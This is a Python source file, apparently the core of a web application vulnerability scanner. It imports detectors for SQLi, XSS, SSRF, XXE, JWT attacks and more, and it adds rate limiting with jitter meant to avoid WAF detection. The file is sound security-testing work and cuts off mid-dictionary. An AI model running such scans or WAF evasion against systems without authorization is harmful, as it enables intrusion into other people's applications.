#!/usr/bin/env python3
"""
Smart Vulnerability Crawler & Predictor
Advanced Web Application Security Analysis Tool with Bypass Integration

Features:
- Intelligent crawling with JavaScript analysis
- Technology fingerprinting
- Context-aware vulnerability prediction
- Automatic wordlist mapping
- Priority scoring for attack vectors
- Bypass integration from application_traceroute
- Extended parameter recognition (hash, path, JS, forms)
- Immediate vulnerability testing
- Behavioral Context Analysis
- Multi-type Authentication Support
- Comprehensive JSON output for exploit orchestration
"""

import sys
import requests
import re
import json
import time
import signal
import secrets
import urllib.parse
from urllib.parse import urlparse, urljoin, parse_qs
from bs4 import BeautifulSoup
# Silence XMLParsedAsHTMLWarning: RSS/Atom feeds are skipped upstream by
# content-type; any residual XML served as text/html is noise here, not a bug.
try:
    from bs4 import XMLParsedAsHTMLWarning as _XMLParsedAsHTMLWarning
    import warnings as _warnings
    _warnings.filterwarnings("ignore", category=_XMLParsedAsHTMLWarning)
except ImportError:  # older bs4 without this warning class
    pass
import hashlib
from collections import defaultdict
import threading
import queue
import logging
from typing import Dict, List, Optional
import base64
import random
from requests.adapters import HTTPAdapter
from requests.packages.urllib3.util.retry import Retry
import concurrent.futures
import difflib
import os
import itertools
from core.paths import RESULTS_BASE_STR, ensure_results_base
from core import bypass_types
from core import __version__
from core.http_session import TimeoutSession


# Max chars of a response body kept for reflection / SQL-error / SSTI detection.
# Large enough that a marker/number past the first 500 chars is not missed (A2).
TEXT_SAMPLE_MAX = 50000


def parse_query_params(query: str):
    """Parse a query string into (name, value) pairs, keeping blank-valued params
    so e.g. ``?id=&submit=go`` still discovers ``id`` (finding A8)."""
    parsed = parse_qs(query, keep_blank_values=True)
    return [(name, (values[0] if values else '')) for name, values in parsed.items()]


def bounded_text_sample(response_text, limit: int = TEXT_SAMPLE_MAX) -> str:
    """Return a bounded sample of a response body for detection logic (A2)."""
    return response_text[:limit] if response_text else ''


def effective_param_value(param, fallback: str = '1') -> str:
    """Value to submit for a discovered parameter: the real value, then the value
    observed at discovery (stored under ``value_sample``), then a fallback.

    Consumers that read only ``value`` silently fell back to a dummy because
    query/path discovery stores the observed value under ``value_sample`` (A8).
    """
    return param.get('value') or param.get('value_sample') or fallback


def path_segment_template(path_segments, index) -> str:
    """Templated path identifying a path-segment slot. Keying dedup on this keeps
    the same slot (same endpoint, different value) deduplicated while preventing
    different endpoints that share an (index, value) from colliding, e.g.
    ``/users/123`` vs ``/orders/123`` (A10)."""
    return '/'.join('{seg}' if j == index else s for j, s in enumerate(path_segments))


# JS identifiers that are object/array/string/etc. members or framework internals
# — NOT request parameters. A ``params.<name>`` extractor otherwise harvests any
# object literally called ``params`` (Swiper.js and many libs name their options
# object exactly that), turning method calls and config keys into bogus params
# and burning hundreds of requests per fake name. Compared lower-cased.
_JS_NOISE_IDENTIFIERS = frozenset({
    # Object / Array / String / Map / Set / Promise / Function members
    'prototype', 'constructor', '__proto__', 'hasownproperty', 'tostring', 'valueof',
    'length', 'name', 'foreach', 'map', 'filter', 'reduce', 'reduceright', 'find',
    'findindex', 'includes', 'indexof', 'lastindexof', 'slice', 'splice', 'push',
    'pop', 'shift', 'unshift', 'concat', 'join', 'reverse', 'sort', 'flat', 'flatmap',
    'fill', 'copywithin', 'every', 'some', 'keys', 'values', 'entries', 'split',
    'replace', 'replaceall', 'match', 'matchall', 'search', 'substr', 'substring',
    'trim', 'trimstart', 'trimend', 'padstart', 'padend', 'repeat', 'startswith',
    'endswith', 'tolowercase', 'touppercase', 'charat', 'charcodeat', 'codepointat',
    'fromcharcode', 'test', 'exec', 'assign', 'freeze', 'create', 'defineproperty',
    'getownpropertynames', 'getprototypeof', 'setprototypeof', 'isarray', 'from', 'of',
    'set', 'get', 'has', 'delete', 'add', 'clear', 'size', 'then', 'catch', 'finally',
    'resolve', 'reject', 'all', 'allsettled', 'race', 'any', 'bind', 'call', 'apply',
    'parse', 'stringify', 'now', 'random', 'round', 'floor', 'ceil', 'abs', 'min', 'max',
    # common DOM / framework members
    'addeventlistener', 'removeeventlistener', 'queryselector', 'queryselectorall',
    'getelementbyid', 'getelementsbyclassname', 'createelement', 'appendchild',
    'setattribute', 'getattribute', 'removeattribute', 'classlist', 'style', 'dataset',
    'innerhtml', 'textcontent', 'value', 'checked', 'target', 'currenttarget',
    'preventdefault', 'stoppropagation', 'default', 'exports', 'module', 'require',
})

# A single page with more than this many distinct ``params.<name>`` accesses is
# almost certainly a library options object (e.g. Swiper), not route parameters —
# the whole generic batch is dropped rather than fuzzed.
_MAX_GENERIC_ROUTE_PARAMS = 12

# Disabilita SSL warnings per security testing
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Verifica TLS: default OFF (scanner che deve raggiungere target con cert
# self-signed/scaduti/misconfigurati), opt-in via env per reti controllate.
# Valore dinamico → niente `verify=False` letterale nel codice nuovo.
_VERIFY_TLS = os.environ.get("SECSUITE_VERIFY_TLS", "").strip().lower() in ("1", "true", "yes", "on")

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

# Optional import for performance monitoring
try:
    import psutil
    PSUTIL_AVAILABLE = True
except ImportError:
    PSUTIL_AVAILABLE = False
    logger.warning("psutil not available - performance monitoring will be limited")

# SQLite Learning System
try:
    from core.learning.learning_db import LearningDB, _hash_target
    LEARNING_DB_AVAILABLE = True
except ImportError:
    LEARNING_DB_AVAILABLE = False

# Optional import for debug logging
try:
    from debug_logger import DebugLogger, DebugSession
    DEBUG_LOGGER_AVAILABLE = True
except ImportError:
    try:
        # Try parent directory (debug_logger is in /core/, crawler is in /core/crawler/)
        import sys
        from pathlib import Path
        parent_dir = str(Path(__file__).parent.parent)
        if parent_dir not in sys.path:
            sys.path.insert(0, parent_dir)
        from debug_logger import DebugLogger, DebugSession
        DEBUG_LOGGER_AVAILABLE = True
    except ImportError:
        DEBUG_LOGGER_AVAILABLE = False
        logger.warning("debug_logger not available - debug mode will be limited")

# Optional import for payload mutation engine
try:
    from extensions.internal_wordlist import PayloadMutationEngine
    MUTATION_ENGINE_AVAILABLE = True
except ImportError:
    try:
        from pathlib import Path
        ext_dir = str(Path(__file__).parent.parent.parent / 'extensions')
        if ext_dir not in sys.path:
            sys.path.insert(0, ext_dir)
        from internal_wordlist import PayloadMutationEngine
        MUTATION_ENGINE_AVAILABLE = True
    except ImportError:
        MUTATION_ENGINE_AVAILABLE = False
        logger.warning("PayloadMutationEngine not available - using static payloads only")
if MUTATION_ENGINE_AVAILABLE and not os.environ.get("SECSUITE_QUIET_IMPORTS"):
    print("✅ Payload mutation engine enabled")

# Optional import for vulnerability verification
try:
    from vulnerability_verifier import (
        VulnerabilityVerifier, _strip_reflection,
        _parse_sqli_sleep_duration, _parse_time_payload_duration,
        _time_based_confirms, _payload_is_time_based,
    )
    VERIFIER_AVAILABLE = True
except ImportError:
    try:
        # Try parent directory
        from pathlib import Path
        parent_dir = str(Path(__file__).parent.parent)
        if parent_dir not in sys.path:
            sys.path.insert(0, parent_dir)
        from vulnerability_verifier import (
            VulnerabilityVerifier, _strip_reflection,
            _parse_sqli_sleep_duration, _parse_time_payload_duration,
            _time_based_confirms, _payload_is_time_based,
        )
        VERIFIER_AVAILABLE = True
    except ImportError:
        VERIFIER_AVAILABLE = False
        _parse_sqli_sleep_duration = lambda _p: None  # noqa: E731
        _parse_time_payload_duration = lambda _p: None  # noqa: E731
        _time_based_confirms = lambda _r, _t: (False, "legacy-threshold")  # noqa: E731
        _payload_is_time_based = lambda _p: False  # noqa: E731
        logger.warning("vulnerability_verifier not available - using basic detection")

# Context-aware XSS detection (probe -> classify context -> breakout -> confirm)
try:
    from detection.xss_context import probe_and_confirm_xss
    XSS_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.xss_context import probe_and_confirm_xss
        XSS_CONTEXT_AVAILABLE = True
    except ImportError:
        XSS_CONTEXT_AVAILABLE = False
        logger.warning("xss_context not available - using flat XSS payloads only")

# Technique-aware SQLi detection (error/union/boolean, execution-confirmed)
try:
    from detection.sqli_context import probe_and_confirm_sqli
    SQLI_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.sqli_context import probe_and_confirm_sqli
        SQLI_CONTEXT_AVAILABLE = True
    except ImportError:
        SQLI_CONTEXT_AVAILABLE = False
        logger.warning("sqli_context not available - using legacy SQLi detection only")

# Engine-aware SSTI detection (arithmetic-eval / engine-error, execution-confirmed)
try:
    from detection.ssti_context import probe_and_confirm_ssti
    SSTI_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.ssti_context import probe_and_confirm_ssti
        SSTI_CONTEXT_AVAILABLE = True
    except ImportError:
        SSTI_CONTEXT_AVAILABLE = False
        logger.warning("ssti_context not available - using legacy SSTI detection only")

# Technique-aware LFI detection (file-read / php://filter, content-confirmed)
try:
    from detection.lfi_context import probe_and_confirm_lfi
    LFI_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.lfi_context import probe_and_confirm_lfi
        LFI_CONTEXT_AVAILABLE = True
    except ImportError:
        LFI_CONTEXT_AVAILABLE = False
        logger.warning("lfi_context not available - using legacy LFI detection only")

# Technique-aware RCE detection (command-exec / command-output, execution-confirmed)
try:
    from detection.rce_context import probe_and_confirm_rce
    RCE_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.rce_context import probe_and_confirm_rce
        RCE_CONTEXT_AVAILABLE = True
    except ImportError:
        RCE_CONTEXT_AVAILABLE = False
        logger.warning("rce_context not available - using legacy RCE detection only")

# Technique-aware open-redirect detection (canary-domain redirect, structural)
try:
    from detection.open_redirect_context import probe_and_confirm_open_redirect
    OPEN_REDIRECT_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.open_redirect_context import probe_and_confirm_open_redirect
        OPEN_REDIRECT_CONTEXT_AVAILABLE = True
    except ImportError:
        OPEN_REDIRECT_CONTEXT_AVAILABLE = False
        logger.warning("open_redirect_context not available - using legacy detection only")

# Technique-aware CRLF / response-header injection detection
try:
    from detection.crlf_context import probe_and_confirm_crlf
    CRLF_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.crlf_context import probe_and_confirm_crlf
        CRLF_CONTEXT_AVAILABLE = True
    except ImportError:
        CRLF_CONTEXT_AVAILABLE = False
        logger.warning("crlf_context not available - using legacy CRLF detection only")

# Technique-aware XPath detection (error / boolean-blind, execution-confirmed)
try:
    from detection.xpath_context import probe_and_confirm_xpath
    XPATH_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.xpath_context import probe_and_confirm_xpath
        XPATH_CONTEXT_AVAILABLE = True
    except ImportError:
        XPATH_CONTEXT_AVAILABLE = False
        logger.warning("xpath_context not available - using legacy XPath detection only")

# CSRF real confirmation engine (replay without token / cross-site Origin),
# run as an isolated post-scan phase (see _finalize_csrf). When unavailable the
# legacy inline heuristic (_csrf_response_confirms) stays in effect.
try:
    from detection.csrf_context import (
        probe_and_confirm_csrf, has_csrf_token, strip_tokens, cross_site_headers,
    )
    CSRF_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.csrf_context import (
            probe_and_confirm_csrf, has_csrf_token, strip_tokens, cross_site_headers,
        )
        CSRF_CONTEXT_AVAILABLE = True
    except ImportError:
        CSRF_CONTEXT_AVAILABLE = False
        logger.warning("csrf_context not available - using legacy CSRF heuristic only")

# Cap on how many state-changing endpoints the isolated CSRF phase will forge
# (each forged request re-performs the action), so the extra traffic stays small.
_CSRF_MAX_ENDPOINTS = 10

# Technique-aware NoSQL detection (error / boolean-blind, execution-confirmed)
try:
    from detection.nosqli_context import probe_and_confirm_nosqli
    NOSQLI_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.nosqli_context import probe_and_confirm_nosqli
        NOSQLI_CONTEXT_AVAILABLE = True
    except ImportError:
        NOSQLI_CONTEXT_AVAILABLE = False
        logger.warning("nosqli_context not available - using legacy NoSQL detection only")

# Technique-aware LDAP detection (error / boolean / auth-bypass, execution-confirmed)
try:
    from detection.ldapi_context import probe_and_confirm_ldapi
    LDAPI_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.ldapi_context import probe_and_confirm_ldapi
        LDAPI_CONTEXT_AVAILABLE = True
    except ImportError:
        LDAPI_CONTEXT_AVAILABLE = False
        logger.warning("ldapi_context not available - using legacy LDAP detection only")

# In-band SSRF detection (cloud-metadata / internal-service disclosure)
try:
    from detection.ssrf_context import probe_and_confirm_ssrf
    SSRF_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.ssrf_context import probe_and_confirm_ssrf
        SSRF_CONTEXT_AVAILABLE = True
    except ImportError:
        SSRF_CONTEXT_AVAILABLE = False
        logger.warning("ssrf_context not available - using OOB SSRF detection only")

# Technique-aware file-upload detection (extension/MIME/magic-byte/polyglot/
# SVG XSS/SVG XXE OOB/filename-injection + TOCTOU validate->move race).
try:
    from detection.file_upload_context import (
        probe_and_confirm_upload,
        UploadResponse as _UploadResponse,
        FetchResponse as _FetchResponse,
    )
    FILE_UPLOAD_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.file_upload_context import (
            probe_and_confirm_upload,
            UploadResponse as _UploadResponse,
            FetchResponse as _FetchResponse,
        )
        FILE_UPLOAD_CONTEXT_AVAILABLE = True
    except ImportError:
        FILE_UPLOAD_CONTEXT_AVAILABLE = False
        logger.warning("file_upload_context not available - skipping upload-focused detection")

# Technique-aware XXE detection (classic file-read / XInclude / error-based /
# blind-OOB). The inject() boundary sends an XML document, so the caller must
# force Content-Type: application/xml on the request.
try:
    from detection.xxe_context import probe_and_confirm_xxe
    XXE_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.xxe_context import probe_and_confirm_xxe
        XXE_CONTEXT_AVAILABLE = True
    except ImportError:
        XXE_CONTEXT_AVAILABLE = False
        logger.warning("xxe_context not available - skipping XXE detection")

# Technique-aware IDOR detection (ID swap / removal / array-wrap). Confirmation
# is baseline-driven (legit vs invalid) so a reflected ID cannot self-confirm.
# The crawler already predicts idor via param_analyzer and loads
# Fuzzing/ID-References.txt through wordlist_mapper; we pipe those candidates
# into the context driver as extra_candidates so the merged detector gets
# dictionary breadth AND structural confirmation.
try:
    from detection.idor_context import (
        probe_and_confirm_idor,
        ResponseView as _IDORResponseView,
    )
    IDOR_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.idor_context import (
            probe_and_confirm_idor,
            ResponseView as _IDORResponseView,
        )
        IDOR_CONTEXT_AVAILABLE = True
    except ImportError:
        IDOR_CONTEXT_AVAILABLE = False
        logger.warning("idor_context not available - skipping context-aware IDOR scan")

# HTTP Parameter Pollution fingerprint. Fired ONCE per (endpoint, parameter)
# as a lightweight fingerprint step: it is primitive intel (which end of a
# duplicated param wins, FIRST/LAST/BOTH, plus optional GATEWAY_DRIFT) rather
# than a direct exploit, so it does not stop the scan -- its output feeds the
# chain planner.
try:
    from detection.hpp_context import probe_and_confirm_hpp, HPPTechnique
    HPP_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.hpp_context import probe_and_confirm_hpp, HPPTechnique
        HPP_CONTEXT_AVAILABLE = True
    except ImportError:
        HPP_CONTEXT_AVAILABLE = False
        logger.warning("hpp_context not available - skipping HPP fingerprint")

# Server-Side Prototype Pollution (Node.js). Fired ONCE per endpoint. The
# detector sends a pollution attempt, then a FOLLOW-UP clean request to the
# same URL in the same session; a marker that only the first request carried
# must not appear in the follow-up unless Object.prototype is polluted.
# FP-free by construction (the marker is cryptographically random and never
# echoed by a non-polluted server).
try:
    from detection.prototype_pollution_context import (
        probe_and_confirm_pp,
        PPTechnique as _PPTechnique,
    )
    PP_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.prototype_pollution_context import (
            probe_and_confirm_pp,
            PPTechnique as _PPTechnique,
        )
        PP_CONTEXT_AVAILABLE = True
    except ImportError:
        PP_CONTEXT_AVAILABLE = False
        logger.warning("prototype_pollution_context not available - skipping SSPP probe")

# CORS misconfiguration probe. Fired ONCE per endpoint; sends 5 Origin
# variations and one OPTIONS preflight, reading ACAO/ACAC response headers
# only (no body parsing). FP-free: a strict server never echoes an
# attacker-controlled origin.
try:
    from detection.cors_context import (
        probe_and_confirm_cors,
        ResponseHeaders as _CORSHeaders,
    )
    CORS_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.cors_context import (
            probe_and_confirm_cors,
            ResponseHeaders as _CORSHeaders,
        )
        CORS_CONTEXT_AVAILABLE = True
    except ImportError:
        CORS_CONTEXT_AVAILABLE = False
        logger.warning("cors_context not available - skipping CORS probe")

# Mass assignment / parameter tampering. Fired ONCE per endpoint on
# POST/PATCH/PUT: augments the known param dict with one sensitive field
# at a time (role/isAdmin/verified/...) and confirms via response echo
# or a follow-up GET on the same resource.
try:
    from detection.mass_assignment_context import (
        probe_and_confirm_mass_assignment,
        SubmitResult as _MASubmitResult,
    )
    MA_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.mass_assignment_context import (
            probe_and_confirm_mass_assignment,
            SubmitResult as _MASubmitResult,
        )
        MA_CONTEXT_AVAILABLE = True
    except ImportError:
        MA_CONTEXT_AVAILABLE = False
        logger.warning("mass_assignment_context not available - skipping MA probe")

# GraphQL misconfiguration detector (introspection / field suggestions /
# batching / alias overload / endpoint fingerprint). Ran per endpoint, not
# per-parameter -- the detection target is the GraphQL service itself.
try:
    from detection.graphql_context import (
        probe_and_confirm_graphql,
        ResponseView as _GraphQLResponseView,
    )
    GRAPHQL_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.graphql_context import (
            probe_and_confirm_graphql,
            ResponseView as _GraphQLResponseView,
        )
        GRAPHQL_CONTEXT_AVAILABLE = True
    except ImportError:
        GRAPHQL_CONTEXT_AVAILABLE = False
        logger.warning("graphql_context not available - skipping GraphQL probe")

# JWT security detector (alg:none / kid-injection / weak-secret / alg-confusion
# / jku-OOB). Scanner-wide: one probe per (session_token, sentinel_endpoint)
# combination, not per-parameter. Requires a valid JWT already captured in
# session.headers Authorization.
try:
    from detection.jwt_context import (
        probe_and_confirm_jwt,
        split_jwt as _split_jwt,
        VerifyResponse as _JWTVerifyResponse,
    )
    JWT_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.jwt_context import (
            probe_and_confirm_jwt,
            split_jwt as _split_jwt,
            VerifyResponse as _JWTVerifyResponse,
        )
        JWT_CONTEXT_AVAILABLE = True
    except ImportError:
        JWT_CONTEXT_AVAILABLE = False
        logger.warning("jwt_context not available - skipping JWT security probe")

# Parallel-burst race-condition detector. Opt-in only (SECSUITE_ENABLE_RACE=1)
# because 10 parallel requests to a state-changing endpoint can CAUSE the
# bug (consume the coupon, double-withdraw, etc.) on a real target. Scope
# is further restricted to POST/PUT/PATCH endpoints whose path name matches
# a conservative state-change heuristic.
_RACE_TESTS_ENABLED = os.environ.get("SECSUITE_ENABLE_RACE", "").strip().lower() in ("1", "true", "yes", "on")
try:
    from detection.race_context import (
        probe_and_confirm_race,
        ResponseView as _RaceResponseView,
    )
    RACE_CONTEXT_AVAILABLE = True
except ImportError:
    try:
        from core.detection.race_context import (
            probe_and_confirm_race,
            ResponseView as _RaceResponseView,
        )
        RACE_CONTEXT_AVAILABLE = True
    except ImportError:
        RACE_CONTEXT_AVAILABLE = False
        logger.warning("race_context not available - skipping parallel-burst race probe")


if not VERIFIER_AVAILABLE or '_strip_reflection' not in dir():
    def _strip_reflection(response_text, payload):
        """Fallback: blank the reflected payload so echoed input cannot be
        mistaken for server-side evidence (see vulnerability_verifier).

        Case-insensitive and multi-encoding, mirroring the canonical helper:
        covers verbatim + html.escape + quote + quote_plus + double-encoded,
        so XXE/SSTI/SSRF payloads echoed with any common encoding cannot
        self-confirm.
        """
        if not payload or not response_text:
            return response_text or ""
        import html as _html
        import urllib.parse as _up
        cleaned = response_text
        variants = [
            payload,
            _html.escape(payload),
            _html.escape(payload, quote=False),
            _up.quote(payload),
            _up.quote(payload, safe=''),
            _up.quote_plus(payload),
            _up.quote(_up.quote(payload, safe=''), safe=''),
        ]
        seen = set()
        for v in variants:
            if not v or v in seen:
                continue
            seen.add(v)
            cleaned = re.sub(re.escape(v), " ", cleaned, flags=re.IGNORECASE)
        return cleaned


# Optional out-of-band (interactsh) support for confirming blind RFI/SSRF.
# The interactsh-client binary is auto-detected; if absent OOB degrades to a
# no-op provider and these vectors are simply not confirmed out-of-band.
try:
    from core.tools.oob import get_default_oob_provider
    OOB_AVAILABLE = True
except Exception:
    try:
        from tools.oob import get_default_oob_provider
        OOB_AVAILABLE = True
    except Exception:
        OOB_AVAILABLE = False

        def get_default_oob_provider(*_a, **_k):
            return None
if VERIFIER_AVAILABLE and not os.environ.get("SECSUITE_QUIET_IMPORTS"):
    print("✅ Vulnerability verifier enabled with auto-learning")

# Optional import for taxonomy/classification
try:
    # Try extensions directory (taxonomy is in /extensions/taxonomy/)
    from pathlib import Path
    extensions_dir = str(Path(__file__).parent.parent.parent / 'extensions')
    if extensions_dir not in sys.path:
        sys.path.insert(0, extensions_dir)
    from taxonomy import SelfLearningTaxonomy, TaxonomyDatabase
    TAXONOMY_AVAILABLE = True
except ImportError:
    try:
        # Alternative path
        from extensions.taxonomy import SelfLearningTaxonomy, TaxonomyDatabase
        TAXONOMY_AVAILABLE = True
    except ImportError:
        TAXONOMY_AVAILABLE = False
        logger.warning("taxonomy module not available - using basic classification")

# Optional import for native vulnerability detection (pure Python, no external tools)
try:
    from core.tools import VulnDetector, SQLiDetector, XSSDetector, DetectionResult, PayloadDB
    NATIVE_DETECTOR_AVAILABLE = True
except ImportError:
    try:
        # Try from tools directory
        tools_dir = str(Path(__file__).parent.parent / 'tools')
        if tools_dir not in sys.path:
            sys.path.insert(0, tools_dir)
        from native_detector import VulnDetector, SQLiDetector, XSSDetector, DetectionResult, PayloadDB
        NATIVE_DETECTOR_AVAILABLE = True
    except ImportError:
        NATIVE_DETECTOR_AVAILABLE = False
        PayloadDB = None
        logger.warning("native_detector not available - using basic detection only")
if NATIVE_DETECTOR_AVAILABLE and not os.environ.get("SECSUITE_QUIET_IMPORTS"):
    print("✅ Native detector enabled (time-based/boolean-based SQLi, XSS)")


class SemanticResponseDiffer:
    """
    Semantic response comparison that ignores dynamic content.

    Standard difflib.SequenceMatcher treats timestamps, CSRF tokens, session IDs,
    and random nonces as real differences, inflating diff ratios and hiding actual
    vulnerability-induced changes. This class normalizes responses before comparison.
    """

    # Patterns to normalize (replace with placeholders before diffing)
    DYNAMIC_PATTERNS = [
        # CSRF tokens / nonces
        (re.compile(r'(name=["\']?(?:csrf|token|nonce|_token|user_token|csrfmiddlewaretoken)["\']?\s+value=["\']?)([^"\'>\s]+)', re.I),
         r'\1[DYNAMIC_TOKEN]'),
        # Session IDs in HTML
        (re.compile(r'(PHPSESSID|JSESSIONID|ASP\.NET_SessionId|session_id|sid)=([a-zA-Z0-9]{16,})', re.I),
         r'\1=[DYNAMIC_SESSION]'),
        # Timestamps (various formats)
        (re.compile(r'\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}'), '[DYNAMIC_TIME]'),
        (re.compile(r'\d{2}/\w{3}/\d{4}:\d{2}:\d{2}:\d{2}'), '[DYNAMIC_TIME]'),
        # Unix timestamps
        (re.compile(r'(?<=[=:"\s])\d{10,13}(?=[&"\s,;])'), '[DYNAMIC_TIMESTAMP]'),
        # Random hex/base64 strings in values (likely tokens)
        (re.compile(r'(value=["\'])([a-f0-9]{32,}|[A-Za-z0-9+/]{32,}={0,2})(["\'])', re.I),
         r'\1[DYNAMIC_VALUE]\3'),
        # Cache busters, version hashes
        (re.compile(r'(\?v=|&v=|_=)\d+'), r'\1[DYNAMIC_VERSION]'),
    ]

    @classmethod
    def normalize(cls, text):
        """Strip dynamic content from response text for comparison."""
        for pattern, replacement in cls.DYNAMIC_PATTERNS:
            text = pattern.sub(replacement, text)
        return text

    @classmethod
    def similarity(cls, response_a, response_b):
        """
        Semantic similarity between two responses.
        Returns float 0.0-1.0 (1.0 = identical after normalization).
        """
        if response_a is None or response_b is None:
            return 0.0
        norm_a = cls.normalize(response_a)
        norm_b = cls.normalize(response_b)
        return difflib.SequenceMatcher(None, norm_a, norm_b).ratio()

    @classmethod
    def has_new_content(cls, baseline, response, patterns):
        """
        Check if response contains NEW matches for any regex pattern
        not present in baseline.

        Returns list of (pattern_name, new_match) tuples.
        """
        new_findings = []
        for name, pattern in patterns:
            resp_matches = set(m.group() for m in re.finditer(pattern, response, re.I | re.M))
            if baseline:
                base_matches = set(m.group() for m in re.finditer(pattern, baseline, re.I | re.M))
                new_matches = resp_matches - base_matches
            else:
                new_matches = resp_matches
            for match in new_matches:
                new_findings.append((name, match))
        return new_findings


class RateLimiter:
    """
    Token bucket rate limiter per evitare blocchi IP/WAF.

    Implementa un sistema di rate limiting globale che limita il numero di richieste
    per secondo, distribuendo uniformemente le richieste nel tempo.
    """

    def __init__(self, requests_per_second=5, jitter=0.3):
        """
        Inizializza il rate limiter con jitter per evitare pattern detection dai WAF.

        Args:
            requests_per_second: Numero massimo di richieste per secondo (default: 5)
            jitter: Fattore di jitter random (0.0 - 1.0, default: 0.3)
        """
        self.rate = requests_per_second
        # rate <= 0 means "no throttle" (unlimited), mirroring --max-time 0.
        self.min_interval = (1.0 / self.rate) if self.rate > 0 else 0.0
        self.jitter = jitter
        self.last_request_time = 0
        self.lock = threading.Lock()

    def wait(self):
        """
        Aspetta il tempo necessario per rispettare il rate limit con jitter.
        Thread-safe. Non tiene il lock durante sleep() per evitare
        di bloccare altri thread inutilmente.
        Il jitter aggiunge un ritardo casuale per evitare pattern regolari
        che i WAF possono rilevare come scanning automatico.
        """
        sleep_time = 0
        with self.lock:
            current_time = time.time()
            elapsed = current_time - self.last_request_time
            # Add random jitter to the interval
            jittered_interval = self.min_interval
            if self.jitter > 0:
                jittered_interval += random.uniform(0, self.min_interval * self.jitter)

            if elapsed < jittered_interval:
                sleep_time = jittered_interval - elapsed
            self.last_request_time = current_time + sleep_time

        if sleep_time > 0:
            time.sleep(sleep_time)

    def set_rate(self, requests_per_second):
        """Modifica il rate limit dinamicamente"""
        with self.lock:
            self.rate = requests_per_second
            self.min_interval = (1.0 / self.rate) if self.rate > 0 else 0.0


class PerformanceMonitor:
    """
    Monitora performance e risorse durante la scansione.

    Traccia:
    - Tempo totale di esecuzione
    - Numero di payload testati
    - Vulnerabilità trovate
    - Utilizzo memoria (se psutil disponibile)
    - Richieste HTTP effettuate
    """

    def __init__(self):
        """Inizializza il monitor"""
        self.start_time = time.time()
        self.payloads_tested = 0
        self.vulnerabilities_found = 0
        self.http_requests = 0
        self.errors = 0
        self.lock = threading.Lock()

    def increment_payloads(self, count=1):
        """Incrementa contatore payload testati"""
        with self.lock:
            self.payloads_tested += count

    def increment_vulnerabilities(self, count=1):
        """Incrementa contatore vulnerabilità trovate"""
        with self.lock:
            self.vulnerabilities_found += count

    def increment_requests(self, count=1):
        """Incrementa contatore richieste HTTP"""
        with self.lock:
            self.http_requests += count

    def increment_errors(self, count=1):
        """Incrementa contatore errori"""
        with self.lock:
            self.errors += count

    def get_stats(self):
        """
        Ritorna statistiche correnti.

        Returns:
            Dictionary con statistiche di performance
        """
        elapsed = time.time() - self.start_time

        stats = {
            'elapsed_seconds': elapsed,
            'elapsed_formatted': self._format_time(elapsed),
            'payloads_tested': self.payloads_tested,
            'vulnerabilities_found': self.vulnerabilities_found,
            'http_requests': self.http_requests,
            'errors': self.errors,
            'requests_per_second': self.http_requests / elapsed if elapsed > 0 else 0,
            'payloads_per_second': self.payloads_tested / elapsed if elapsed > 0 else 0,
        }

        # Aggiungi info memoria se psutil disponibile
        if PSUTIL_AVAILABLE:
            try:
                process = psutil.Process()
                memory_info = process.memory_info()
                stats['memory_mb'] = memory_info.rss / 1024 / 1024
                stats['memory_percent'] = process.memory_percent()
            except Exception as e:
                logger.debug(f"Error getting memory stats: {e}")

        return stats

    def log_stats(self, prefix="Performance"):
        """
        Logga statistiche correnti.

        Args:
            prefix: Prefisso per il messaggio di log
        """
        stats = self.get_stats()

        log_msg = (
            f"{prefix}: {stats['elapsed_formatted']} elapsed, "
            f"{stats['http_requests']} HTTP requests ({stats['requests_per_second']:.1f}/s), "
            f"{stats['payloads_tested']} payloads tested ({stats['payloads_per_second']:.1f}/s), "
            f"{stats['vulnerabilities_found']} vulnerabilities found"
        )

        if 'memory_mb' in stats:
            log_msg += f", Memory: {stats['memory_mb']:.1f}MB ({stats['memory_percent']:.1f}%)"

        if stats['errors'] > 0:
            log_msg += f", Errors: {stats['errors']}"

        logger.info(log_msg)

    def _format_time(self, seconds):
        """Formatta secondi in formato leggibile"""
        if seconds < 60:
            return f"{seconds:.1f}s"
        elif seconds < 3600:
            minutes = seconds / 60
            return f"{minutes:.1f}m"
        else:
            hours = seconds / 3600
            return f"{hours:.1f}h"


class VulnerabilityLogger:
    """Gestisce il salvataggio immediato delle vulnerabilità rilevate"""

    # Synthetic path-segment dedup labels the crawler mints internally
    # (path_id_N, path_uuid_N, path_b64_N, path_token_N, path_file_N).
    # The backend never reads these — see _is_synthetic_path_param.
    _SYNTHETIC_PATH_PARAM_RE = re.compile(r'^path_(?:id|uuid|b64|token|file)_\d+$')

    # Mapping vulnerabilità → CWE/OWASP/Severity
    VULN_METADATA = {
        'HPP': {
            'cwe_id': 'CWE-235', 'cwe_name': 'Improper Handling of Extra Parameters',
            'owasp': 'A05:2021 - Security Misconfiguration', 'cvss': 0.0, 'severity': 'INFO',
            'verify_tool': 'manual',
        },
        'SQLI': {
            'cwe_id': 'CWE-89', 'cwe_name': 'SQL Injection',
